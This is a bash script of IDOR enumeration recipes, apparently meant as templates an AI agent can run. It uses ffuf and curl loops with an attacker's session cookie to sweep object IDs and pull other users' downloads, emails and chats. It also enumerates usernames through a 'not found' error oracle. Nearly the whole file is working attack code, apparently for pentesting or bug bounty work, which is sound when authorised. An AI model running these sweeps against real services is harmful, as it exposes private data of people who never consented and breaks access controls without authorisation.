#!/usr/bin/env bash
# IDOR id-enumeration recipes (agent-executable, no Burp). Source: HackTricks IDOR + SnailSploit.
# Keep a VALID authenticated session while sweeping. HEAVY sweeps run on the VPS (metered local
# link) — see ../../methodology/agent_tooling.md. These are templates; adapt to the target.

TOKEN="${TOKEN:?export TOKEN=<attacker session cookie value>}"

# 1) Integer sweep on a download/object endpoint; keep only real hits.
#    ffuf -fr drops the 404-style template so only leaks survive.
ffuf_sweep() {
  ffuf -u "http://target/download.php?id=FUZZ" \
       -H "Cookie: PHPSESSID=$TOKEN" \
       -w <(seq 0 6000) -fr 'File Not Found' -o hits.json -of json
  jq -r '.results[].url' hits.json
}

# 2) curl loop on a JSON API — flag responses that carry a victim field (e.g. .email).
curl_loop() {
  for id in $(seq 64185742 -1 64185700); do
    curl -s -X PUT 'https://target/api/lead/cem-xhr' \
         -H 'Content-Type: application/json' -H "Cookie: auth=$TOKEN" \
         -d '{"lead_id":'"$id"'}' | jq -e '.email' >/dev/null && echo "HIT $id"
  done
}

# 3) Combinatorial two-id fuzz (e.g. chat between two users), then drop symmetric dupes.
combo_sweep() {
  ffuf -u 'http://target/chat.php?chat_users[0]=NUM1&chat_users[1]=NUM2' \
       -w <(seq 1 62):NUM1 -w <(seq 1 62):NUM2 \
       -H "Cookie: PHPSESSID=$TOKEN" -ac -o chats.json -of json
  jq -r '.results[] | select((.input.NUM1|tonumber) < (.input.NUM2|tonumber)) | .url' chats.json
}

# 4) Username/file error-oracle enumeration (filter on the "not found" string).
user_oracle() {
  ffuf -u 'http://target/view.php?username=FUZZ&file=test.doc' \
       -b "PHPSESSID=$TOKEN" -w /opt/SecLists/Usernames/Names/names.txt -fr 'User not found'
}

# 5) Plain Python range (portable):
#   for id in range(1,1000): r=session.get(f".../api/documents/{id}"); print(id) if r.ok
